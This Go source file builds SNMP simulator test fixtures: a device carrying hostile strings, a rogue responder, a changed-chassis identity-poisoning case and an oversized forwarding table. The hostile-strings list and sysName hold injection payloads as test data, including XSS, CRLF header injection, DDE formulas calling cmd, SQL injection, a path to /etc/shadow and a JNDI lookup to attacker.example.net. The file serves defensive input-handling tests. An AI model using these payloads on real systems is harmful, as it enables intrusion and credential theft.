package gen

import (
	"fmt"
	"strings"
)

// DefaultFDBRows is the FDB size of fdb-oversized: above the 100,000-row
// per-table bound of SEC-038 and the 50,000-entry stream of C-COL-03.
const DefaultFDBRows = 110_000

// Special fixture identifiers.
const (
	HostileID   = "hostile-strings"
	OversizedID = "fdb-oversized"
	RogueID     = "rogue-responder"
	ChangedID   = "chassis-changed"
)

// Hostile strings (SPEC-004 section 8, SEC-020): markup, CRLF and header
// injection, spreadsheet formulas, terminal escapes, bidirectional overrides,
// invalid UTF-8, a NUL byte, template and lookup syntax and a 255-octet value.
var hostile = []string{
	"<script>alert('onm-test')</script>",
	"eth1\r\nX-Injected: onm-test",
	"=cmd|' /C calc'!A0",
	"+SUM(1+1)*cmd|' /C calc'!A0",
	"@SUM(1+1)",
	"\x1b[31mred\x1b[0m\x1b]0;title\x07",
	"\u202egnp.exe",
	"'; DROP TABLE device; --",
	"../../../../etc/shadow",
	"${jndi:ldap://attacker.example.net/a}",
	"{{7*7}}${7*7}<%= 7*7 %>",
	"bad\xff\xfeutf8",
	"nul\x00byte",
	`"},"admin":true,"x":{"`,
	strings.Repeat("A", 255),
}

// Special returns the fixtures for SPEC-004 and SPEC-002 tests. fdbRows sets
// the size of fdb-oversized; 0 leaves that fixture out.
func Special(seed uint64, fdbRows int) []Fixture {
	l := newLab(seed)
	out := []Fixture{hostileFixture(seed), rogueFixture(seed, l), changedFixture(seed)}
	if fdbRows > 0 {
		out = append(out, oversizedFixture(seed, fdbRows))
	}
	return out
}

// CuratedSpecial returns the special fixtures committed under
// testdata/fixtures/special. fdb-oversized (about 6 MB) is generated only.
func CuratedSpecial(seed uint64) []Fixture { return Special(seed, 0) }

func hostileFixture(seed uint64) Fixture {
	d := newDevice(seed, TierSDevices+1, accessPoint, 0, demoAP)
	d.id, d.addr = HostileID, hostileAddr
	d.sysName = `"><img src=x onerror=alert(1)>.example.net`
	d.desc = "Access point whose strings are hostile: markup, CRLF, formulas, escapes, invalid UTF-8 (SEC-020)"
	for i, s := range hostile {
		d.ifaces = append(d.ifaces, &iface{index: i + 1, name: s, ifType: 6, speed: 1000,
			mac: deviceMAC(kindDevice, d.n, i+1), alias: hostile[len(hostile)-1-i], up: true, physical: i == 0})
	}
	d.mgmtIf = 1
	r := d.records()
	r = replace(r, oid(sysPrefix+".4.0"), func(r *records, arcs []uint64) { r.str(arcs, hostile[2]) })
	r = replace(r, oid(sysPrefix+".1.0"), func(r *records, arcs []uint64) { r.str(arcs, hostile[0]+"\r\n"+hostile[1]) })
	r = replace(r, oid(sysPrefix+".6.0"), func(r *records, arcs []uint64) { r.str(arcs, hostile[5]+hostile[6]) })
	return d.fixture(seed, r)
}

// replace swaps the record at arcs for what set writes.
func replace(r records, arcs []uint64, set func(*records, []uint64)) records {
	var out records
	for _, rec := range r {
		if !equal(rec.arcs, arcs) {
			out = append(out, rec)
		}
	}
	set(&out, arcs)
	return out
}

func equal(a, b []uint64) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// rogueFixture is an unknown device inside the tier-S range that answers the
// tier-S credentials and claims LLDP neighbours it does not have. Tests read the
// simulator log to see which credentials discovery sent it (SPEC-004 section 8).
func rogueFixture(seed uint64, l *lab) Fixture {
	m := model{"Unknown", "rogue", "0.0.1", "99.1", "RGE",
		func(n int) string { return fmt.Sprintf("port%d", n) }, 1000}
	d := newDevice(seed, TierSDevices+2, access, 0, m)
	d.id, d.addr, d.sysName = RogueID, rogueAddr, "rogue.example.net"
	d.desc = "Rogue SNMP responder inside the tier-S range: answers the tier-S credentials, unknown sysObjectID"
	d.addPorts(2)
	d.mgmtIf = d.addLogical("mgmt0", 53)
	// One-sided claim: core-1 does not list it as a neighbour.
	d.links[1] = neighbour{l.cores[0], 12}
	d.port(1).up = true
	return d.fixture(seed, d.records())
}

// changedFixture is access-001 answering with another chassis id and MAC
// addresses: same address, sysName and serial number (identity poisoning, M2).
// Tests serve it in place of access-001.
func changedFixture(seed uint64) Fixture {
	l := newLab(seed)
	d := l.accesses[0]
	d.macKind = kindChanged
	for _, f := range d.ifaces {
		f.mac = deviceMAC(kindChanged, d.n, f.index)
		if !f.physical {
			f.mac = deviceMAC(kindChanged, d.n, 0)
		}
	}
	d.id = ChangedID
	d.desc = "access-001 answering with a changed chassis id and MAC addresses (identity poisoning, M2); serve it instead of access-001"
	return d.fixture(seed, d.records())
}

// oversizedFixture is an access switch whose FDB has rows entries, for
// bounded-walk tests. Only dot1qTpFdbPort is filled, to keep the file small.
func oversizedFixture(seed uint64, rows int) Fixture {
	d := newDevice(seed, TierSDevices+3, access, 0, exampleAccess)
	d.id, d.addr, d.sysName = OversizedID, oversizedAddr, "fdb-oversized.lab.example.net"
	d.desc = fmt.Sprintf("Access switch with %d FDB entries, above the SEC-038 bound of 100,000 rows", rows)
	d.addPorts(4)
	d.mgmtIf = d.addLogical("Vlan1", 53)
	d.vlans = map[int]string{mgmtVLAN: "default", userVLAN: "users"}
	for _, f := range d.ifaces {
		f.up = true
	}
	r := d.records()
	for i := range rows {
		mac := []byte{0x02, 0x4f, 0x4e, kindFlood | byte(i>>16), byte(i >> 8), byte(i)}
		r.integer(oid(fdbEntryO+".2", append([]uint64{userVLAN}, macArcs(mac)...)...), i%4+1)
	}
	return d.fixture(seed, r)
}
